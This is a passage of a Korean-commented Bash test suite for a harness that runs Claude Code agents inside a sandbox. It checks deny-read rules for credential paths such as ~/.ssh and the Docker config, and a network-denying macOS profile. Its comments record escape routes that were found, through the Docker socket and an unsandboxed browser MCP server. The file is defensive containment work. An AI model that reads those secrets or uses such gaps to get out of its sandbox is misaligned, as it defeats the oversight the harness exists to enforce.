  h feature add --id all --desc "모두" --acceptance true --security "인증" >/dev/null
  assert_contains "$(h prompt review all)" "- S6:"
}

test_security_mark_edit_reopens() {
  add_feature a "에이" 'true'
  h feature verify a >/dev/null 2>&1
  assert_eq "$(status_of a)" "verified"
  h feature edit a --security "인가 — 남의 기록" >/dev/null
  assert_eq "$(status_of a)" "pending" "(대조표 항목이 바뀌니 받은 판정은 무효다)"
  assert_eq "$(jq -c '.features[0].security' .harness/features.json)" '{"by":"사람","reason":"인가 — 남의 기록"}'
  h feature edit a --security '' >/dev/null
  assert_eq "$(jq -c '.features[0].security // null' .harness/features.json)" 'null'
}

test_design_import_carries_security_column() {
  write_design docs/design/calc.md "사람 결정: 없음"
  # 기능 분해 표에만 "보안" 열을 더한다(머리 · 구분 줄은 그 표의 것만)
  awk '/^\| id \| 설명 \| acceptance \|$/ { print "| id | 설명 | acceptance | 보안 |"; getline; print "|---|---|---|---|"; next }
       /^\| calc-sub \|/ { print $0 " 입력 — 숫자 검증 |"; next } /^\| calc-mul \|/ { print $0 " - |"; next } { print }' \
    docs/design/calc.md > d.tmp && mv d.tmp docs/design/calc.md
  assert_exit 0 h design check docs/design/calc.md
  h design import docs/design/calc.md >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "calc-sub") | .security' .harness/features.json)" '{"by":"설계","reason":"입력 — 숫자 검증"}'
  assert_eq "$(jq -c '.features[] | select(.id == "calc-mul") | .security // null' .harness/features.json)" 'null'
}

# 보안 칸의 항목은 design check 가 미리 본다 — 보지 않아 check 를 통과한 설계가 import 도중에 멈추고 앞 기능만 원장에 남았다
test_design_check_rejects_unknown_security_items() {
  jq '.review.securityCriteria = ["security-backend.md"]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  write_design docs/design/calc.md "사람 결정: 없음"
  awk '/^\| id \| 설명 \| acceptance \|$/ { print "| id | 설명 | acceptance | 보안 |"; getline; print "|---|---|---|---|"; next }
       /^\| calc-sub \|/ { print $0 " S2 — 입력 |"; next } /^\| calc-mul \|/ { print $0 " S99, S2 — 없는 항목 |"; next } { print }' \
    docs/design/calc.md > d.tmp && mv d.tmp docs/design/calc.md
  local out
  out="$(h design check docs/design/calc.md 2>&1)"
  assert_contains "$out" "기능 calc-mul 의 보안 칸에 이 프로젝트 보안 기준에 없는 항목: S99 (있는 것: S1 S2"
  assert_not_contains "$out" "calc-sub 의 보안 칸"
  assert_exit 1 h design import docs/design/calc.md
  assert_eq "$(jq '.features | length' .harness/features.json 2>/dev/null || echo 0)" "0" "(check 에서 막혀 아무 기능도 넣지 않는다)"
}

# 입력창 위 band(hooks/harness-band.tsx)가 그리는 한 줄 — 통과/전체, 사람이 손댈 것, 켜진 선택 기능
test_feature_status_line_for_band() {
  add_feature a "첫째" 'true'
  add_feature b "둘째" 'false'
  assert_eq "$(h feature status --line)" "🧭 하네스 통과 0/2 · 선택 기능 꺼짐"
  assert_eq "$(h feature status --line --json | jq -c '{attention, total, passing}')" '{"attention":false,"total":2,"passing":0}'
  h feature ask b --question "캐시는 어디에?" >/dev/null
  h options on light >/dev/null
  local line
  line="$(h feature status --line --json)"
  assert_eq "$(jq -r .line <<<"$line")" "🧭 하네스 통과 0/2 · 판단 필요 1 · 켜짐: 경량 모드"
  assert_eq "$(jq -r .attention <<<"$line")" "true" "(사람이 손댈 것이 있으면 band 가 노란색)"
}

# ── 샌드박스 루프 (loop.headless.sandbox) ────────────────────────────
# fake_platform <uname -s 출력> [with-tools] → PATH 앞에 둘 폴더. with-tools 면 bwrap · socat 도 둔다(리눅스 샌드박스 도구)
fake_platform() {  # fake_platform <uname -s> [with-tools] [uname -r]
  local dir
  dir="$(mktemp -d)"
  printf '#!/bin/sh\n[ "$1" = -r ] && { echo %s; exit 0; }\necho %s\n' "${3:-6.1.0}" "$1" > "$dir/uname"
  if [[ "${2:-}" == with-tools ]]; then printf '#!/bin/sh\nexit 0\n' > "$dir/bwrap"; cp "$dir/bwrap" "$dir/socat"; fi
  # macOS 인 척할 때는 sandbox-exec 도 둔다 — 하네스는 절대 경로를 보므로 HARNESS_SANDBOX_EXEC 로 가리킨다(Linux CI 에는 없다)
  [[ "$1" == Darwin ]] && printf '#!/bin/sh\nexit 0\n' > "$dir/sandbox-exec"
  chmod +x "$dir"/*
  printf '%s\n' "$dir"
}

# 켜면 loop run 이 Claude Code 샌드박스 설정을 넘긴다: 빠져나갈 길은 닫고, 하네스가 쓰는 api.anthropic.com 은 늘 열고, 비밀 폴더는 막는다
test_loop_run_passes_sandbox_settings() {
  add_feature a "첫째" 'true'
  assert_not_contains "$(h loop run --dry-run)" "--settings" "(끄면 넘기지 않는다)"
  jq '.loop.headless.sandbox = {enabled: true, allowedDomains: ["example.org"], allowWrite: ["~/.cache/tool"]}
      | .loop.headless.sandbox.denyRead = ($defaults[0].loop.headless.sandbox.denyRead + ["/etc/harness-secret", "keys/private"])' \
    --slurpfile defaults "$ROOT/presets/_defaults.json" .harness/project.json > p.tmp \
    && mv p.tmp .harness/project.json && git commit -qam "샌드박스"
  local bin platform settings
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  platform="$(fake_platform Linux with-tools)"
  assert_exit 0 env PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  assert_eq "$(jq -c '.sandbox | {enabled, failIfUnavailable, allowUnsandboxedCommands, autoAllowBashIfSandboxed}' <<<"$settings")" \
    '{"enabled":true,"failIfUnavailable":true,"allowUnsandboxedCommands":false,"autoAllowBashIfSandboxed":true}'
  assert_eq "$(jq -c '.sandbox.network.allowedDomains' <<<"$settings")" '["api.anthropic.com","example.org"]'
  assert_eq "$(jq -c '.sandbox.filesystem.allowWrite' <<<"$settings")" '["~/.cache/tool"]'
  assert_contains "$(jq -r '.sandbox.filesystem.denyRead | join(" ")' <<<"$settings")" "~/.ssh"
  assert_contains "$(jq -r '.sandbox.filesystem.denyRead | join(" ")' <<<"$settings")" "~/.docker/config.json" "(~/.docker 는 자격 증명만 — 폴더째 막으면 Docker 소켓에 닿지 못했다, 현장 보고 W1)"
  assert_eq "$(jq -c '.sandbox.network | has("allowLocalBinding")' <<<"$settings")" "false" "(generic 은 로컬 포트를 열지 않는다)"
  # 파일 도구(Read)는 샌드박스 밖이다 — 같은 목록을 막음 규칙으로도 넘긴다(권한 모드를 바꿔도 걸린다, 연구 sandbox-mitigations S02).
  #   규칙의 경로 문법: ~/x 홈 · //x 절대 경로 · ./x 지금 폴더
  local deny
  deny="$(jq -r '.permissions.deny | join(" ")' <<<"$settings")"
  assert_contains "$deny" "Read(~/.ssh)"
  assert_contains "$deny" "Read(~/.docker/config.json)"
  assert_contains "$deny" "Read(//etc/harness-secret)" "(절대 경로는 // 로 — / 하나는 설정 파일 기준 상대 경로다)"
  assert_contains "$deny" "Read(./keys/private)"
}

# claude 에 넘기는 설정은 하나로 합친다(T22): claude 는 --settings 를 여러 번 주면 마지막 것만 쓴다(실측 — 앞의 제외가 무시됐다).
#   사용자가 claudeArgs 에 준 --settings · 샌드박스 · 격리의 전역 CLAUDE.md 제외(claudeMdExcludes)를 한 객체로, 배열은 이어 붙인다.
#   격리 제외가 필요한 까닭: 홈 아래 프로젝트는 상위 폴더 탐색으로 전역 CLAUDE.md 가 "project instructions" 로 실려 --setting-sources 로 막히지 않는다
test_loop_merges_settings_into_one_and_excludes_global_claude_md() {
  add_feature a "첫째" 'true'
  h options on loop-isolation >/dev/null 2>&1
  jq '.loop.models = {implementer: "opus", reviewer: "opus"}
      | .loop.headless.claudeArgs = ((.loop.headless.claudeArgs // []) + ["--settings", "{\"permissions\":{\"deny\":[\"Bash(rm:*)\"]}}"])
      | .loop.headless.sandbox = {enabled: true}' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "격리 · 샌드박스 · 사용자 설정"
  local bin platform cfg settings
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  platform="$(fake_platform Linux with-tools)"
  cfg="$(mktemp -d)"
  env PATH="$platform:$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_eq "$(grep -cx -- '--settings' "$bin/args")" "1" "(--settings 는 한 번만 — 여러 번이면 마지막 것만 쓰인다)"
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  assert_eq "$(jq -c '.permissions.deny[0]' <<<"$settings")" '"Bash(rm:*)"' "(사용자 설정이 살아 있다)"
  assert_eq "$(jq -c '.permissions.deny | index("Read(~/.ssh)") != null' <<<"$settings")" "true" "(샌드박스의 읽기 막음 규칙과 이어 붙는다)"
  assert_eq "$(jq -c '.sandbox.enabled' <<<"$settings")" "true" "(샌드박스도)"
  assert_eq "$(jq -c '.claudeMdExcludes' <<<"$settings")" "$(jq -cn --arg d "$cfg" '[($d + "/CLAUDE.md"), ($d + "/rules/**")]')" "(격리의 전역 지시 제외)"
  # 격리를 끄면 제외도 없다
  h options off loop-isolation >/dev/null 2>&1
  git add -A && git commit -qm "격리 끔"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$platform:$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run >/dev/null 2>&1
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  assert_eq "$(jq -c 'has("claudeMdExcludes")' <<<"$settings")" "false"
}

# ── macOS 브라우저 서버 (lib/sandbox_browser.sh, 연구 sandbox-mitigations S01) ──
# fake_browser_server <결과 폴더> [fail] → 가짜 sandbox-exec 경로. 받은 인자 · 프로필을 남기고 "Listening on" 을 낸 뒤 죽을 때까지 잔다.
#   fail 이면 오류를 내고 바로 끝난다. 하네스 캐시에는 같은 판의 가짜 playwright-core(실행 파일 경로는 있는 파일)를 둔다
fake_browser_server() {
  local out="$1" mode="${2:-}"
  mkdir -p "$out/cache/1.2.3/node_modules/playwright-core"
  echo '{"name":"playwright-core","version":"1.2.3","main":"index.js"}' > "$out/cache/1.2.3/node_modules/playwright-core/package.json"
  echo 'module.exports = { chromium: { executablePath: () => process.execPath } };' > "$out/cache/1.2.3/node_modules/playwright-core/index.js"
  echo '// 가짜 cli' > "$out/cache/1.2.3/node_modules/playwright-core/cli.js"
  cat > "$out/sandbox-exec" <<FAKE
#!/usr/bin/env bash
printf '%s\n' "\$@" > "$out/args"
cp "\$2" "$out/profile"
echo "\$\$" > "$out/pid"
[[ "$mode" == fail ]] && { echo "Error: listen EADDRINUSE"; exit 1; }
port=""; path=""
while [[ \$# -gt 0 ]]; do case "\$1" in --port) port="\$2"; shift ;; --path) path="\$2"; shift ;; esac; shift; done
echo "Listening on ws://127.0.0.1:\$port\$path"
exec sleep 300
FAKE
  chmod +x "$out/sandbox-exec"
  printf '%s\n' "$out/sandbox-exec"
}

# 샌드박스 · macOS · Playwright 설정이면 브라우저만 샌드박스 밖 좁힌 프로필로 띄우고 시험이 붙을 주소를 넘긴다.
#   프로필: 통신 localhost 만(유닉스 소켓도 막음 — 열어 둔 프로필은 Docker 소켓으로 빠져나갔다) · 쓰기 임시 폴더만 · denyRead 그대로.
#   서버 코드는 저장소와 같은 판을 하네스 캐시에서(저장소의 node_modules 는 샌드박스 안에서 고칠 수 있다). 실행이 끝나면 서버를 내린다
test_sandbox_browser_server_runs_browser_outside_with_narrow_profile() {
  add_feature a "첫째" 'true'
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  echo 'export default {}' > playwright.config.ts
  mkdir -p node_modules/playwright-core && echo '{"version":"1.2.3"}' > node_modules/playwright-core/package.json
  printf 'node_modules/\n' >> .gitignore
  git add -A && git commit -qm "샌드박스 · Playwright"
  local platform bin fake out settings endpoint port secret profile
  fake="$(mktemp -d)"
  platform="$(fake_platform Darwin)"
  local -x HARNESS_SANDBOX_EXEC; HARNESS_SANDBOX_EXEC="$(fake_browser_server "$fake")"
  local -x HARNESS_BROWSER_SERVER_DIR="$fake/cache"
  assert_contains "$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')" \
    "Playwright 브라우저는 샌드박스 밖 브라우저 서버(playwright-core 1.2.3)로 띄운다"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  out="$(env PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run 2>&1)"
  assert_contains "$out" "🌐 loop: 브라우저 서버를 띄웠다"
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  endpoint="$(jq -r '.env.PW_TEST_CONNECT_WS_ENDPOINT // ""' <<<"$settings")"
  assert_eq "$([[ "$endpoint" =~ ^ws://127\.0\.0\.1:[0-9]+/[0-9a-f]{32}$ ]] && echo ok || echo "$endpoint")" "ok" "(주소는 localhost · 128비트 무작위 경로)"
  port="${endpoint#ws://127.0.0.1:}"; port="${port%%/*}"; secret="${endpoint##*/}"
  assert_eq "$(sed -n '1p;3,4p' "$fake/args" | tr '\n' ' ')" "-f node $fake/cache/1.2.3/node_modules/playwright-core/cli.js " "(하네스 캐시의 같은 판 · 프로필을 씌워)"
  assert_eq "$(sed -n '5,$p' "$fake/args" | tr '\n' ' ')" "run-server --host 127.0.0.1 --port $port --path /$secret " "(--unsafe 없이)"
  profile="$(cat "$fake/profile")"
  assert_contains "$profile" '(deny network-outbound)'
  assert_contains "$profile" '(allow network-outbound (remote ip "localhost:*"))'
  assert_not_contains "$profile" "unix-socket" "(유닉스 소켓을 열면 Docker 소켓으로 빠져나갔다)"
  assert_contains "$profile" '(deny file-write*)'
  assert_contains "$profile" "(deny file-read* (subpath \"$HOME/.ssh\"))" "(denyRead 와 같은 목록)"
  assert_contains "$profile" '(deny appleevent-send lsopen job-creation file-mount)'
  assert_eq "$(kill -0 "$(cat "$fake/pid")" 2>/dev/null && echo alive || echo stopped)" "stopped" "(실행이 끝나면 서버를 내린다)"
  # 끄면 예전처럼 알리기만 한다
  jq '.loop.headless.sandbox.browserServer = false' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "끔"
  assert_contains "$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')" \
    "브라우저 서버를 쓸 수 없다: loop.headless.sandbox.browserServer 가 false"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_eq "$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args" | jq -c '.env.PW_TEST_CONNECT_WS_ENDPOINT // "없음"')" '"없음"'
  rm -rf "$fake"
}

# 쓸 수 없으면 까닭을 알리고(설치 전 · 서버 캐시가 샌드박스 쓰기 허용 안), 띄우지 못하면 모델을 부르기 전에 멈춘다
test_sandbox_browser_server_problems_stop_before_model() {
  [[ "$WINDOWS_SHELL" -eq 1 ]] && return 0   # 샌드박스는 네이티브 Windows 에서 켤 수 없다(sandbox_platform_problem). 다른 OS 인 척하는 이 시험은 Git Bash 의 경로 변환에 걸린다(T37)
  add_feature a "첫째" 'true'
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  echo 'export default {}' > playwright.config.ts
  git add -A && git commit -qm "샌드박스 · Playwright"
  local platform bin fake out
  fake="$(mktemp -d)"
  platform="$(fake_platform Darwin)"
  local -x HARNESS_SANDBOX_EXEC; HARNESS_SANDBOX_EXEC="$(fake_browser_server "$fake" fail)"
  local -x HARNESS_BROWSER_SERVER_DIR="$fake/cache"
  assert_contains "$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')" \
    "브라우저 서버를 쓸 수 없다: Playwright 설정 옆에 설치된 playwright-core 가 없다"
  mkdir -p node_modules/playwright-core && echo '{"version":"1.2.3"}' > node_modules/playwright-core/package.json
  printf 'node_modules/\n' >> .gitignore
  jq --arg d "$fake" '.loop.headless.sandbox.allowWrite = [$d]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_contains "$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')" \
    "샌드박스 안에서 서버 코드를 고칠 수 있다" "(캐시가 쓰기 허용 안이면 밖에서 돌리지 않는다)"
  jq '.loop.headless.sandbox.allowWrite = []' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "설치 · 쓰기 허용 비움"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  out="$(env PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run 2>&1)" && fail "서버를 못 띄웠는데 끝까지 돌았다"
  assert_contains "$out" "브라우저 서버를 띄우지 못했다 — 서버가 20초 안에 뜨지 않았다 — Error: listen EADDRINUSE"
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped" "(모델을 부르지 않았다)"
  rm -rf "$fake"
}

# 화면 확인 MCP 도 같은 좁은 프로필로 감싼다(macOS 샌드박스 루프): MCP 서버는 샌드박스 밖이라 검증자가 아무 주소에나 갈 수 있었다.
#   npx @playwright/mcp → sandbox-exec -f <프로필> node <하네스 캐시의 cli.js> … --isolated --no-sandbox --output-dir <임시>(실측: 셋이 없으면
#   쓰기 막힘 · 겹친 샌드박스로 화면이 죽었다). 서버 코드는 모델 전에 받고, 못 받으면 모델을 부르지 않는다. 다른 모양의 정의는 감싸지 않고 알린다
test_sandbox_wraps_browser_mcp_in_narrow_profile() {
  [[ "$WINDOWS_SHELL" -eq 1 ]] && return 0   # 샌드박스는 네이티브 Windows 에서 켤 수 없다(sandbox_platform_problem). 다른 OS 인 척하는 이 시험은 Git Bash 의 경로 변환에 걸린다(T37)
  add_feature a "에이" 'true'
  recommend_playwright
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "샌드박스 · 화면 확인"
  local cfg bin tools fake platform defs=.harness/runs/agents.json def out
  cfg="$(mktemp -d)"; tools="$(mktemp -d)"; fake="$(mktemp -d)"
  echo '{"mcpServers": {"playwright": {"command": "npx"}}}' > "$cfg/.claude.json"
  printf '#!/bin/sh\nexit 0\n' > "$tools/npx"
  cat > "$tools/npm" <<FAKE
#!/usr/bin/env bash
[[ -f "$fake/npm-fail" ]] && exit 1
[[ "\$1 \$2" == "view @playwright/mcp" ]] && { echo 9.9.9; exit 0; }
if [[ "\$1" == install ]]; then mkdir -p "\$3/node_modules/@playwright/mcp"; echo '//' > "\$3/node_modules/@playwright/mcp/cli.js"; exit 0; fi
exit 1
FAKE
  chmod +x "$tools/npx" "$tools/npm"
  platform="$(fake_platform Darwin)"
  local -x HARNESS_SANDBOX_EXEC="$platform/sandbox-exec"
  local -x HARNESS_BROWSER_SERVER_DIR="$fake/cache"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"; sed -i.bak '2i\
[[ "$1 $2" == "mcp list" ]] \&\& exit 0
' "$bin/claude"
  out="$(env PATH="$platform:$tools:$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run 2>&1)"
  def="$(jq -c '."harness-browser-reviewer".mcpServers[0]."harness-playwright"' "$defs")"
  assert_eq "$(jq -r '.command' <<<"$def")" "$HARNESS_SANDBOX_EXEC"
  assert_eq "$(jq -c '.args[0:4]' <<<"$def")" "$(jq -cn --arg d "$fake/cache" '["-f", ($d + "/browser.sb"), "node", ($d + "/mcp/current/node_modules/@playwright/mcp/cli.js")]')"
  assert_eq "$(jq -c '.args[4:7]' <<<"$def")" '["--isolated","--no-sandbox","--output-dir"]'
  assert_eq "$(jq -r '.args[7] | endswith("/harness-playwright-mcp")' <<<"$def")" "true" "(결과 파일은 사용자 임시 폴더로)"
  assert_eq "$(readlink "$fake/cache/mcp/current")" "9.9.9" "(모델 전에 서버 코드를 받았다)"
  assert_contains "$(cat "$fake/cache/browser.sb")" "(deny network-outbound)"
  assert_contains "$(env PATH="$platform:$tools:$PATH" CLAUDE_CONFIG_DIR="$cfg" HARNESS_AGENT_DEFS="$PWD/$defs" bash "$HARNESS" feature preflight --json | jq -r '.notes | join("\n")')" \
    "화면 확인 MCP(harness-playwright)의 브라우저도 샌드박스 밖 좁힌 격리로 띄운다"
  # 서버 코드를 받지 못하면 모델을 부르지 않는다
  rm -rf "$fake/cache/mcp"; touch "$fake/npm-fail"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"; sed -i.bak '2i\
[[ "$1 $2" == "mcp list" ]] \&\& exit 0
' "$bin/claude"
  out="$(env PATH="$platform:$tools:$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run 2>&1)" && fail "MCP 를 못 받았는데 끝까지 돌았다"
  assert_contains "$out" "화면 확인 MCP(@playwright/mcp)를 하네스 캐시에 받지 못했다"
  assert_eq "$(test -e "$bin/.called" && echo called || echo skipped)" "skipped" "(모델을 부르지 않았다)"
  # 다른 모양의 정의는 감싸지 않고 알린다
  rm -f "$fake/npm-fail"
  printf '#!/bin/sh\nexit 0\n' > "$tools/bunx"; chmod +x "$tools/bunx"
  jq '.loop.headless.agentMcp.browser.definition = {type: "stdio", command: "bunx", args: ["@playwright/mcp"]}' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "다른 정의"
  env PATH="$platform:$tools:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run --dry-run >/dev/null 2>&1
  assert_eq "$(jq -r '."harness-browser-reviewer".mcpServers[0]."harness-playwright".command' "$defs")" "bunx"
  assert_contains "$(env PATH="$platform:$tools:$PATH" CLAUDE_CONFIG_DIR="$cfg" HARNESS_AGENT_DEFS="$PWD/$defs" bash "$HARNESS" feature preflight --json | jq -r '.notes | join("\n")')" \
    "모양이 아니라 감싸지 않았다 — 그 브라우저는 샌드박스 밖에서 통신 제한 없이 돈다"
  rm -rf "$fake" "$tools"
}

# 샌드박스를 켠 실행은 끝난 뒤 막힌 통신 · 쓰기를 대화 기록에서 모아 trace(loop-sandbox) · 보고서 · 끝 줄에 싣는다(연구 sandbox-mitigations S03).
#   Bash 결과만 센다 — Read 로 그 블록이 적힌 문서를 읽은 결과는 세지 않는다. 하네스는 무엇도 열지 않는다
test_sandbox_loop_reports_blocked_network_and_writes() {
  [[ "$WINDOWS_SHELL" -eq 1 ]] && return 0   # 샌드박스는 네이티브 Windows 에서 켤 수 없다(sandbox_platform_problem). 다른 OS 인 척하는 이 시험은 Git Bash 의 경로 변환에 걸린다(T37)
  add_feature a "첫째" 'true'
  local bin cfg platform out ev report base
  cfg="$(mktemp -d)"
  base="$cfg/projects/-fake-project"
  mkdir -p "$base/sess-sb/subagents/workflows/wf_1"
  { jq -cn '{type: "assistant", message: {content: [{type: "tool_use", id: "b1", name: "Bash"}, {type: "tool_use", id: "r1", name: "Read"}]}}'
    jq -cn '{type: "user", message: {content: [{type: "tool_result", tool_use_id: "b1",
      content: "npm ERR! network\n<sandbox_violations>\ndeny network-outbound registry.npmjs.org:443 (user denied)\ndeny network-outbound registry.npmjs.org:443 (user denied)\n</sandbox_violations>"}]}}'
    jq -cn '{type: "user", message: {content: [{type: "tool_result", tool_use_id: "r1",
      content: "<sandbox_violations>\ndeny network-outbound docs-example.invalid:443 (user denied)\n</sandbox_violations>"}]}}'
  } > "$base/sess-sb.jsonl"
  { jq -cn '{type: "assistant", message: {content: [{type: "tool_use", id: "b2", name: "Bash"}]}}'
    jq -cn --arg h "$HOME" '{type: "user", message: {content: [{type: "tool_result", tool_use_id: "b2",
      content: [{type: "text", text: ("touch: " + $h + "/.gradle/lock: Operation not permitted")}]}]}}'
  } > "$base/sess-sb/subagents/workflows/wf_1/agent-a1.jsonl"
  bin="$(fake_loop_claude '{"type":"result","session_id":"sess-sb","result":"끝"}')"
  # 끄면 모으지 않는다
  env PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_eq "$(grep -c '"event":"loop-sandbox"' .harness/trace.jsonl)" "0" "(샌드박스를 끈 실행은 모으지 않는다)"
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "샌드박스"
  h feature edit a --status pending >/dev/null 2>&1 || true
  platform="$(fake_platform Linux with-tools)"
  bin="$(fake_loop_claude '{"type":"result","session_id":"sess-sb","result":"끝"}')"
  out="$(env PATH="$platform:$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" bash "$HARNESS" loop run 2>&1)"
  ev="$(jq -c 'select(.event == "loop-sandbox")' .harness/trace.jsonl | tail -n 1)"
  assert_eq "$(jq -c '.network' <<<"$ev")" '[{"target":"registry.npmjs.org:443","count":2}]' "(Read 결과의 블록은 세지 않는다)"
  assert_eq "$(jq -c '.files' <<<"$ev")" '[{"path":"~/.gradle/lock","how":"오류 출력","count":1}]' "(워커 기록 · 홈은 ~ 로)"
  assert_contains "$out" "샌드박스가 막은 것 — 통신 registry.npmjs.org:443 ×2 / 쓰기 ~/.gradle/lock ×1"
  report="$(cat .harness/runs/report.md)"
  assert_contains "$report" "## 샌드박스에 막힌 것 — 마지막 실행"
  assert_contains "$report" "| registry.npmjs.org:443 | 2 |"
  assert_contains "$report" "| ~/.gradle/lock | 오류 출력 | 1 |"
  assert_not_contains "$report" "$HOME/.gradle" "(보고서에 개인 경로를 남기지 않는다)"
  assert_eq "$(jq -c '.loop.headless.sandbox.allowedDomains // []' .harness/project.json)" '[]' "(하네스는 무엇도 열지 않는다)"
}

# 빌드 · 테스트 도구가 샌드박스 안에서 돌게 더 여는 것(현장 보고 W1): 로컬 포트 · 소켓 · 샌드박스 밖 명령 · 시작 때 계산한 환경 변수
test_sandbox_passes_toolchain_allowances() {
  add_feature a "첫째" 'true'
  jq '.loop.headless.sandbox = {enabled: true, allowLocalBinding: true, allowUnixSockets: ["/var/run/docker.sock"], allowMachLookup: ["com.apple.FSEvents"],
        excludedCommands: ["docker compose *"], envFromCommands: {HARNESS_PROBE_HOME: "printf fake-jdk", HARNESS_PROBE_EMPTY: "true"}}' \
    .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "샌드박스"
  local platform bin settings out
  platform="$(fake_platform Darwin)"
  local -x HARNESS_SANDBOX_EXEC="$platform/sandbox-exec"   # 이 시험 안에서만(같은 셸의 뒤 시험으로 새지 않게)
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  assert_eq "$(jq -c '.sandbox.network | {allowLocalBinding, allowUnixSockets, allowMachLookup}' <<<"$settings")" \
    '{"allowLocalBinding":true,"allowUnixSockets":["/var/run/docker.sock"],"allowMachLookup":["com.apple.FSEvents"]}'
  assert_eq "$(jq -c '.sandbox.excludedCommands' <<<"$settings")" '["docker compose *"]'
  # 값은 경로 모양을 피한다 — Git Bash 는 / 로 시작하는 인자를 Windows 프로그램(jq.exe)에 넘길 때 Windows 경로로 바꾼다(T32).
  #   실제 사용에서는 그 변환이 맞다(Windows 프로그램은 /usr/… 를 모른다). 이 시험이 보려는 것은 전달이다
  assert_eq "$(jq -c '.env' <<<"$settings")" '{"HARNESS_PROBE_HOME":"fake-jdk"}' "(빈 출력은 넘기지 않는다)"
  bin="$(fake_loop_claude '{"stopReason":"all-done"}')"
  env HARNESS_PROBE_HOME=/mine PATH="$platform:$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  settings="$(awk 'prev == "--settings" { print; exit } { prev = $0 }' "$bin/args")"
  assert_eq "$(jq -c '.env // {}' <<<"$settings")" '{}' "(이미 값이 있으면 그대로 둔다 — claude 가 물려받는다)"
  out="$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')"
  assert_contains "$out" "더 연 것: 로컬 포트 · 소켓 /var/run/docker.sock · Mach 조회 com.apple.FSEvents"
  assert_not_contains "$out" "Playwright 의 Chromium" "(Playwright 시험 설정이 없으면 알리지 않는다)"
  mkdir -p web && echo 'export default {}' > web/playwright.config.ts
  assert_contains "$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join("\n")')" \
    "macOS 샌드박스 안에서는 Playwright 의 Chromium 이 뜨지 않는다" "(Mach 서비스 등록 거부 — 실측, T13)"
  rm -rf web
  assert_contains "$out" "넘기는 환경 변수: HARNESS_PROBE_HOME"
  assert_contains "$out" "샌드박스 밖에서 도는 명령(loop.headless.sandbox.excludedCommands — 격리되지 않는다): docker compose *"
  out="$(PATH="$(fake_platform Linux with-tools):$PATH" h feature preflight --json | jq -r '.notes | join("\n")')"
  assert_contains "$out" "allowLocalBinding 은 Linux · WSL2 에서 효과가 없다"
  assert_contains "$out" "allowUnixSockets 는 Linux · WSL2 에서 쓰이지 않는다"
  assert_contains "$out" "allowMachLookup 은 macOS 에서만 쓰인다"
  assert_eq "$(jq -c '.loop.headless.sandbox | {allowLocalBinding, envFromCommands}' "$ROOT/presets/spring.json")" \
    '{"allowLocalBinding":true,"envFromCommands":{"JAVA_HOME":"/usr/libexec/java_home"}}' "(Gradle 은 로컬 소켓 · macOS java 는 JAVA_HOME 이 있어야 샌드박스 안에서 돈다)"
}

# 워크스페이스가 있으면 스택마다의 캐시 · 저장소를 합친다 — 한 루프가 서버 · 웹 빌드를 다 돌린다
test_sandbox_joins_workspace_stacks() {
  make_workspace_project
  ws_patch '.loop.headless.sandbox.enabled = true'
  local platform notes
  platform="$(fake_platform Linux with-tools)"
  notes="$(PATH="$platform:$PATH" h feature preflight --json | jq -r '.notes | join(" ")')"
